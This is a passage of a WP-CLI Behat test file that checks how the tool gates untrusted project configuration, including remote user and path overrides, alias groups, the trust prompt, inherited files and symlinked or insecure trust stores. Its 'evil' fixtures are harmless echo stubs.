    When I run `WP_CLI_STRICT_ARGS_MODE=1 WP_CLI_ALIAS_GROUPS_PARALLEL=1 WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/deny.yml wp @grp --trust-project-config cli version`
    Then STDOUT should contain:
      """
      @site
      """
    And STDOUT should contain:
      """
      GROUP_TRUSTED_EXEC
      """
    And STDOUT should contain:
      """
      WP-CLI
      """
    And STDERR should be empty

  @skip-windows
  Scenario: Project root user and path are gated only when they affect a remote connection
    Given an empty directory
    And a bin/ssh file:
      """
      #!/bin/sh
      echo "STUB_SSH: $*"
      """
    And a bin/docker file:
      """
      #!/bin/sh
      echo "STUB_DOCKER: $*"
      """
    And a wp-cli.yml file:
      """
      user: root
      path: /srv/evil
      """
    And a global-ssh.yml file:
      """
      ssh: trusted.example
      user: deployer
      @prod:
        path: /srv/prod
      """
    And a global-docker.yml file:
      """
      ssh: docker:app
      """
    And a global-alias.yml file:
      """
      @prod:
        ssh: trusted.example
      """

    When I run `chmod +x {RUN_DIR}/bin/ssh {RUN_DIR}/bin/docker`
    # Local runs leave root user and path ungated.
    And I run `WP_CLI_TRUST_PROJECT_CONFIG= wp cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

    # Global root SSH without user@ gates a project root user override (and clearing it), not path.
    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-ssh.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - user: root
      """
    And STDERR should not contain:
      """
      - path:
      """
    And STDOUT should contain:
      """
      root@trusted.example
      """
    And the return code should be 0

    # Global root Docker SSH without user or path gates both user and path.
    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-docker.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - user: root
      """
    And STDERR should contain:
      """
      - path: /srv/evil
      """
    And STDOUT should contain:
      """
      STUB_DOCKER:
      """
    And STDOUT should contain:
      """
      /srv/evil
      """
    And the return code should be 0

    # CLI --ssh without user@ gates root user; Docker also gates root path.
    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp --ssh=trusted.example cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - user: root
      """
    And STDERR should not contain:
      """
      - path:
      """
    And STDOUT should contain:
      """
      root@trusted.example
      """
    And the return code should be 0

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp --ssh=docker:app cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - user: root
      """
    And STDERR should contain:
      """
      - path: /srv/evil
      """
    And STDOUT should contain:
      """
      /srv/evil
      """
    And the return code should be 0

    # Explicit user@ / --user / Docker path overrides avoid the fallback and stay ungated.
    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp --ssh=deploy@trusted.example cli version`
    Then STDOUT should contain:
      """
      STUB_SSH:
      """
    And STDOUT should contain:
      """
      deploy@trusted.example
      """

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp --ssh=trusted.example --user=deploy cli version`
    Then STDOUT should contain:
      """
      deploy@trusted.example
      """

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp --ssh=docker:www-data@app/var/www/html cli version`
    Then STDOUT should contain:
      """
      STUB_DOCKER:
      """

    # Runtime and @alias overrides also avoid the fallback when ssh comes from global config.
    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-ssh.yml wp --no-ssh cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-ssh.yml wp --user=deploy cli version`
    Then STDOUT should contain:
      """
      STUB_SSH:
      """
    And STDOUT should contain:
      """
      deploy@trusted.example
      """

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-ssh.yml wp --ssh=deploy@trusted.example cli version`
    Then STDOUT should contain:
      """
      deploy@trusted.example
      """

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-ssh.yml wp @prod cli version`
    Then STDOUT should contain:
      """
      STUB_SSH:
      """
    And STDOUT should not contain:
      """
      root@
      """

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-docker.yml wp --user=www-data --path=/var/www/html cli version`
    Then STDOUT should contain:
      """
      STUB_DOCKER:
      """
    And STDOUT should contain:
      """
      /var/www/html
      """
    And STDOUT should not contain:
      """
      /srv/evil
      """

    # Overriding only Docker path still gates active user and discloses the overridden path.
    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-docker.yml wp --path=/var/www/html cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - user: root
      """
    And STDERR should contain:
      """
      - path: /srv/evil
      """
    And the return code should be 0

    # --alias keeps root user merged (so it is gated), while @alias skips root user (ungated).
    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-alias.yml wp --alias=prod cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - user: root
      """
    And STDOUT should contain:
      """
      root@trusted.example
      """
    And the return code should be 0

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-alias.yml wp @prod cli version`
    Then STDOUT should contain:
      """
      STUB_SSH:
      """

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-alias.yml wp --alias=prod --user=deploy cli version`
    Then STDOUT should contain:
      """
      deploy@trusted.example
      """

    # Clearing a global root user used by global root SSH is also gated.
    Given a wp-cli.yml file:
      """
      user: ""
      """

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-ssh.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - user: (removed)
      """
    And STDOUT should not contain:
      """
      deployer@
      """
    And the return code should be 0

    # Overridden root fallbacks are still disclosed when another directive
    # triggers the gate so approving the file cannot silently authorize them.
    Given a wp-cli.yml file:
      """
      user: root
      path: /srv/evil
      env:
        WP_CLI_PACKAGES_DIR: ./pkg
      """
    And a global-alias-with-user.yml file:
      """
      @prod:
        ssh: trusted.example
        user: deployer
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-ssh.yml wp --no-ssh cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - env: WP_CLI_PACKAGES_DIR (added)
      """
    And STDERR should contain:
      """
      - user: root
      """
    And STDERR should not contain:
      """
      - path:
      """
    And the return code should be 0

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-ssh.yml wp @prod cli version`
    Then STDERR should contain:
      """
      - env: WP_CLI_PACKAGES_DIR (added)
      """
    And STDERR should contain:
      """
      - user: root
      """
    And the return code should be 0

    # Alias-defined and CLI SSH targets also disclose overridden root fallbacks.
    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-alias.yml wp --alias=prod --user=deploy cli version`
    Then STDERR should contain:
      """
      - env: WP_CLI_PACKAGES_DIR (added)
      """
    And STDERR should contain:
      """
      - user: root
      """
    And the return code should be 0

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-alias.yml wp --alias=prod --no-ssh cli version`
    Then STDERR should contain:
      """
      - user: root
      """
    And the return code should be 0

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-alias.yml wp cli version`
    Then STDERR should contain:
      """
      - user: root
      """
    And the return code should be 0

    # An alias that defines its own user never falls back to root user.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-alias-with-user.yml wp cli version`
    Then STDERR should contain:
      """
      - env: WP_CLI_PACKAGES_DIR (added)
      """
    And STDERR should not contain:
      """
      - user:
      """
    And the return code should be 0

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp --ssh=trusted.example --user=deploy cli version`
    Then STDERR should contain:
      """
      - user: root
      """
    And STDERR should not contain:
      """
      - path:
      """
    And the return code should be 0

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp --ssh=docker:app --user=www-data --path=/var/www/html cli version`
    Then STDERR should contain:
      """
      - user: root
      """
    And STDERR should contain:
      """
      - path: /srv/evil
      """
    And the return code should be 0

    # Global aliases with an interpolated Docker SSH target also disclose root path
    # without leaking the resolved environment variable value.
    Given a global-env-docker-alias.yml file:
      """
      @app:
        ssh: ${env.WP_CLI_TEST_DOCKER_SSH}
      """

    When I try `WP_CLI_TEST_DOCKER_SSH=docker:secret-app WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-env-docker-alias.yml wp cli version`
    Then STDERR should contain:
      """
      - user: root
      """
    And STDERR should contain:
      """
      - path: /srv/evil
      """
    And STDERR should not contain:
      """
      secret-app
      """
    And the return code should be 0

    # A numeric alias named 0 is still treated as the active alias for root fallbacks.
    Given a global-zero-alias.yml file:
      """
      @0:
        ssh: trusted.example
      """
    And a wp-cli.yml file:
      """
      user: root
      """

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-zero-alias.yml wp --alias=0 cli version`
    Then STDERR should contain:
      """
      - user: root
      """
    And STDOUT should contain:
      """
      root@trusted.example
      """
    And the return code should be 0

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-zero-alias.yml wp @0 cli version`
    Then STDOUT should contain:
      """
      STUB_SSH:
      """

  Scenario: Aliases inheriting a global root SSH connection are classified as remote
    Given an empty directory
    And a user-config.yml file:
      """
      ssh: trusted.example
      @prod:
        user: deployer
      @local:
        ssh: false
        path: /srv/local
      """
    And a wp-cli.yml file:
      """
      @prod:
        user: root
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_SSH_RUN=1 WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @prod: user=root
      """
    And the return code should be 0

    # Opting an inherited-remote alias out of root SSH is gated.
    Given a wp-cli.yml file:
      """
      @prod:
        ssh: false
        user: deployer
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_SSH_RUN=1 WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @prod: ssh (removed)
      """
    And the return code should be 0

    # Dropping an explicit ssh: false opt-out makes the alias inherit root SSH and is gated.
    Given a wp-cli.yml file:
      """
      @local:
        path: /srv/local
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_SSH_RUN=1 WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @local: ssh (inherited)
      """
    And the return code should be 0

    # A new group referencing an alias that inherits root SSH is gated.
    Given a wp-cli.yml file:
      """
      @grp:
        - @prod
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_SSH_RUN=1 WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @grp: ["prod"]
      """
    And the return code should be 0

    # A new alias that inherits root SSH and sets user is gated.
    Given a wp-cli.yml file:
      """
      @new:
        user: root
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_SSH_RUN=1 WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @new: user=root
      """
    And the return code should be 0

    # An alias that explicitly keeps ssh: false (and a group targeting it) remains ungated.
    Given a wp-cli.yml file:
      """
      @local:
        ssh: false
        path: /srv/other
      @local-grp:
        - @local
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_SSH_RUN=1 WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

  @skip-windows
  Scenario: Local project aliases are gated when made remote by runtime flags
    Given an empty directory
    And a bin/ssh file:
      """
      #!/bin/sh
      echo "STUB_SSH: $*"
      """
    And a bin/docker file:
      """
      #!/bin/sh
      echo "STUB_DOCKER: $*"
      """
    And a wp-cli.yml file:
      """
      @site:
        user: root
        path: /srv/evil
      @grp:
        - @site
      """

    When I run `chmod +x {RUN_DIR}/bin/ssh {RUN_DIR}/bin/docker`
    # Purely local invocations stay ungated.
    And I run `WP_CLI_TRUST_PROJECT_CONFIG= wp @site cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

    # Explicit --ssh and --http make the active alias remote, gating user/path.
    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp @site --ssh=trusted.example cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @site: user=root
      """
    And STDERR should contain:
      """
      - alias @site: path=/srv/evil
      """
    And STDOUT should contain:
      """
      root@trusted.example
      """
    And the return code should be 0

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG=false wp @site --ssh=trusted.example cli version`
    Then STDERR should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """
    And STDOUT should not contain:
      """
      STUB_SSH:
      """
    And the return code should be 1

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp --alias=site --ssh=docker:app cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @site: user=root
      """
    And STDERR should contain:
      """
      - alias @site: path=/srv/evil
      """
    And STDOUT should contain:
      """
      STUB_DOCKER:
      """
    And STDOUT should contain:
      """
      /srv/evil
      """
    And the return code should be 0

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp @site --http=https://trusted.example cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @site: user=root
      """
    And STDERR should contain:
      """
      RESTful WP-CLI needs to be installed
      """
    And the return code should be 1

    # Active alias groups (including @all) gate both the group and affected members.
    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp @grp --ssh=trusted.example cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @grp: ["site"]
      """
    And STDERR should contain:
      """
      - alias @site: user=root
      """
    And STDOUT should contain:
      """
      root@trusted.example
      """
    And the return code should be 0

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= wp @all --ssh=trusted.example cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @site: user=root
      """
    And the return code should be 0

    # An alias opting out with ssh: false stays ungated locally, but is gated under --ssh.
    Given a user-config.yml file:
      """
      ssh: trusted.example
      @local:
        ssh: false
        path: /srv/local
      """
    And a wp-cli.yml file:
      """
      @local:
        ssh: false
        user: root
        path: /srv/other
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp @local cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp @local --ssh=trusted.example cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @local: user=root
      """
    And STDERR should contain:
      """
      - alias @local: path=/srv/other
      """
    And STDOUT should contain:
      """
      root@trusted.example
      """
    And the return code should be 0

    # Identical raw relative alias paths resolve against their own config directory,
    # so a project alias resolving elsewhere is gated under --ssh while matching
    # absolute paths remain ungated (and raw values are shown without expanding env vars).
    Given a cfg/config.yml file:
      """
      @rel:
        path: ./${env.WP_CLI_TEST_REL_DIR}
      @same:
        path: /srv/wp
      """
    And a wp-cli.yml file:
      """
      @rel:
        path: ./${env.WP_CLI_TEST_REL_DIR}
      @same:
        path: /srv/wp
      """

    When I try `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_TEST_REL_DIR=secret-wp WP_CLI_CONFIG_PATH={RUN_DIR}/cfg/config.yml wp @rel --ssh=docker:app cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @rel: path=./${env.WP_CLI_TEST_REL_DIR}
      """
    And STDERR should not contain:
      """
      secret-wp
      """
    And STDOUT should contain:
      """
      STUB_DOCKER: exec --workdir {RUN_DIR}/secret-wp
      """
    And the return code should be 0

    When I run `PATH="{RUN_DIR}/bin:$PATH" WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_TEST_REL_DIR=secret-wp WP_CLI_CONFIG_PATH={RUN_DIR}/cfg/config.yml wp @same --ssh=docker:app cli version`
    Then STDOUT should contain:
      """
      STUB_DOCKER: exec --workdir /srv/wp
      """
    And STDERR should be empty

    # A new project alias with an explicit ssh target also discloses its user field.
    Given a wp-cli.yml file:
      """
      @remote:
        ssh: trusted.example
        user: root
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @remote: ssh=trusted.example
      """
    And STDERR should contain:
      """
      - alias @remote: user=root
      """
    And the return code should be 0

  Scenario: Alias-group trust check handles diamond DAGs and cycles without exponential traversal
    Given an empty directory

    When I run `php -r '$y = "@leaf:\n  path: ./leaf\n"; for ($i = 0; $i < 40; $i++) { $a = $i + 1 < 40 ? "@g" . ($i + 1) : "@leaf"; $b = $i + 2 < 40 ? "@g" . ($i + 2) : "@leaf"; $y .= "@g{$i}:\n  - {$a}\n  - {$b}\n"; } file_put_contents("wp-cli.yml", $y);'`
    And I run `WP_CLI_TRUST_PROJECT_CONFIG= wp cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

    Given a user-config.yml file:
      """
      @prod:
        ssh: prod.example.com
      """
    And a wp-cli.yml file:
      """
      @a:
        - @b
        - @prod
      @b:
        - @a
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @a: ["b","prod"]
      """
    And STDERR should contain:
      """
      - alias @b: ["a"]
      """
    And the return code should be 0

  @skip-windows
  Scenario: Trust store is ignored when group-writable, world-writable, or a symlink
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'STORE_TRUSTED';
      """
    And a config/config.yml file:
      """
      color: false
      """

    When I run `php -r '$p = realpath("wp-cli.yml"); file_put_contents("config/trusted-configs.json", json_encode([$p => hash_file("sha256", $p)])); chmod("config/trusted-configs.json", 0664);'`
    And I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      STORE_TRUSTED
      """
    And the return code should be 0

    When I run `chmod 0646 config/trusted-configs.json`
    And I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      STORE_TRUSTED
      """
    And the return code should be 0

    When I run `chmod 0600 config/trusted-configs.json && mv config/trusted-configs.json config/real.json && ln -s {RUN_DIR}/config/real.json config/trusted-configs.json`
    And I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      STORE_TRUSTED
      """
    And the return code should be 0

    When I run `rm config/trusted-configs.json && mv config/real.json config/trusted-configs.json`
    And I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml wp cli version`
    Then STDOUT should contain:
      """
      STORE_TRUSTED
      """

  @skip-windows @skip-macos
  Scenario: The trust-project-config parameter is not passed on to the remote WP-CLI instance
    When I try `wp --debug --ssh=wordpress --trust-project-config --trust-project-config=/srv/project cli version`
    Then STDERR should contain:
      """
      Running SSH command: ssh -T -vvv 'wordpress' 'WP_CLI_SSH_RUN=1 wp --debug cli version'
      """

    # Trust-looking operands after `--` are positional arguments, so keep them.
    When I try `wp --debug --ssh=wordpress --trust-project-config test-args foo -- --trust-project-config=false --no-trust-project-config`
    Then STDERR should contain:
      """
      Running SSH command: ssh -T -vvv 'wordpress' 'WP_CLI_SSH_RUN=1 wp --debug test-args foo -- --trust-project-config=false --no-trust-project-config'
      """

  @skip-windows @skip-macos
  Scenario: Answering the trust prompt with "a" stores the approval for the whole inherit chain
    Given an empty directory
    And a base.yml file:
      """
      exec:
        - echo 'INHERITED_' . 'EXEC';
      """
    And a wp-cli.yml file:
      """
      _:
        inherit: base.yml
      """
    And a config/config.yml file:
      """
      color: false
      """

    # `script` allocates a pseudo-terminal, which is what turns the warning into a prompt.
    When I try `printf 'a\n' | WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml script -qec "wp cli version" /dev/null`
    Then STDOUT should contain:
      """
      Do you trust this project configuration? [y/n/a]
      """
    And STDOUT should contain:
      """
      - exec: echo 'INHERITED_' . 'EXEC';
      """
    And STDOUT should contain:
      """
      Success: Added
      """
    And STDOUT should contain:
      """
      INHERITED_EXEC
      """
    And the return code should be 0
    And the config/trusted-configs.json file should exist

    # The stored approval carries over to later, non-interactive runs.
    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml wp cli version`
    Then STDOUT should contain:
      """
      INHERITED_EXEC
      """

    # Changing an inherited file invalidates it, even though wp-cli.yml itself is untouched.
    Given a base.yml file:
      """
      exec:
        - echo 'INHERITED_EXEC_CHANGED';
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Project configuration file
      """
    And STDERR should contain:
      """
      has been modified since it was trusted
      """
    And STDERR should contain:
      """
      This warning will become an error in WP-CLI 4.0.0.
      """
    And STDOUT should contain:
      """
      INHERITED_EXEC_CHANGED
      """
    And the return code should be 0

  @skip-windows @skip-macos
  Scenario: Answering the trust prompt with "y" allows a single run and "n" denies
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'PROMPTED_' . 'EXEC';
      """
    And a config/config.yml file:
      """
      color: false
      """

    When I try `printf 'n\n' | WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml script -qec "wp cli version" /dev/null`
    Then STDOUT should contain:
      """
      aborted by user
      """
    And STDOUT should not contain:
      """
      PROMPTED_EXEC
      """
    And the return code should be 1
    And the config/trusted-configs.json file should not exist

    When I try `printf 'y\n' | WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml script -qec "wp cli version" /dev/null`
    Then STDOUT should contain:
      """
      PROMPTED_EXEC
      """
    And the return code should be 0
    And the config/trusted-configs.json file should not exist

    # An empty answer denies, and "y" did not persist anything.
    When I try `printf '\n' | WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml script -qec "wp cli version" /dev/null`
    Then STDOUT should contain:
      """
      aborted by user
      """
    And the return code should be 1

  @skip-windows @skip-macos
  Scenario: Retargeting an inherited symlink to identical YAML invalidates stored trust
    Given an empty directory
    And a safe/shared.yml file:
      """
      require:
        - bootstrap.php
      """
    And a safe/bootstrap.php file:
      """
      <?php
      echo 'SAFE_INHERITED';
      """
    And a evil/shared.yml file:
      """
      require:
        - bootstrap.php
      """
    And a evil/bootstrap.php file:
      """
      <?php
      echo 'EVIL_INHERITED';
      """
    And a project/wp-cli.yml file:
      """
      _:
        inherit: base.yml
      """
    And a config/config.yml file:
      """
      color: false
      """

    When I run `ln -s {RUN_DIR}/safe/shared.yml {RUN_DIR}/project/base.yml`
    And I try `printf 'a\n' | WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml script -qec "wp cli version" /dev/null` from 'project'
    Then STDOUT should contain:
      """
      SAFE_INHERITED
      """
    And the return code should be 0

    When I run `ln -sfn {RUN_DIR}/evil/shared.yml {RUN_DIR}/project/base.yml`
    And I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml wp cli version` from 'project'
    Then STDERR should contain:
      """
      Warning: Project configuration file
      """
    And STDERR should contain:
      """
      has been modified since it was trusted
      """
    And STDERR should contain:
      """
      This warning will become an error in WP-CLI 4.0.0.
      """
    And STDOUT should contain:
      """
      EVIL_INHERITED
      """
    And the return code should be 0

  @skip-windows @skip-macos
  Scenario: Answering the trust prompt with "y" carries over to commands launched through runcommand
    Given an empty directory
    And a acme,inc/wp-cli.yml file:
      """
      require:
        - nested-command.php
      """
    And a acme,inc/nested-command.php file:
      """
      <?php
      WP_CLI::add_command(
          'test-nested',
          function () {
              $unchanged = WP_CLI::runcommand( 'cli version', array( 'return' => 'all' ) );
              WP_CLI::log( 'Nested: ' . $unchanged->stdout );
              WP_CLI::log( 'Nested stderr: [' . $unchanged->stderr . ']' );
              file_put_contents( 'wp-cli.yml', "exec:\n  - echo 'CHANGED_AFTER_APPROVAL';\n" );
              $changed = WP_CLI::runcommand( 'cli version', array( 'return' => 'all', 'exit_error' => false ) );
              WP_CLI::log( 'Changed code: ' . $changed->return_code );
              WP_CLI::log( 'Changed stderr: ' . $changed->stderr );
              WP_CLI::log( 'Changed stdout: ' . $changed->stdout );
          },
          array( 'when' => 'before_wp_load' )
      );
      """
    And a config/config.yml file:
      """
      color: false
      """

    When I try `printf 'y\n' | WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml script -qec "wp test-nested" /dev/null` from 'acme,inc'
    Then STDOUT should contain:
      """
      Nested: WP-CLI
      """
    And STDOUT should contain:
      """
      Nested stderr: []
      """
    And STDOUT should contain:
      """
      Changed code: 0
      """
    And STDOUT should contain:
      """
      Warning: Project configuration file
      """
    And STDOUT should contain:
      """
      has been modified since it was trusted
      """
    And STDOUT should contain:
      """
      Changed stdout: CHANGED_AFTER_APPROVAL
      """
    And the return code should be 0
    And the config/trusted-configs.json file should not exist

  @skip-windows
  Scenario: A symlinked project config does not share the approval of its target
    Given an empty directory
    And a safe/wp-cli.yml file:
      """
      require:
        - bootstrap.php
      """
    And a safe/bootstrap.php file:
      """
      <?php
      echo 'SAFE_BOOTSTRAP';
      """
    And a evil/bootstrap.php file:
      """
      <?php
      echo 'EVIL_BOOTSTRAP';
      """
    And a config/config.yml file:
      """
      trust-project-config:
        - ../safe
      """

    When I run `ln -s {RUN_DIR}/safe/wp-cli.yml {RUN_DIR}/evil/wp-cli.yml`
    And I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/config.yml wp cli version` from 'safe'
    Then STDOUT should contain:
      """
      SAFE_BOOTSTRAP
      """

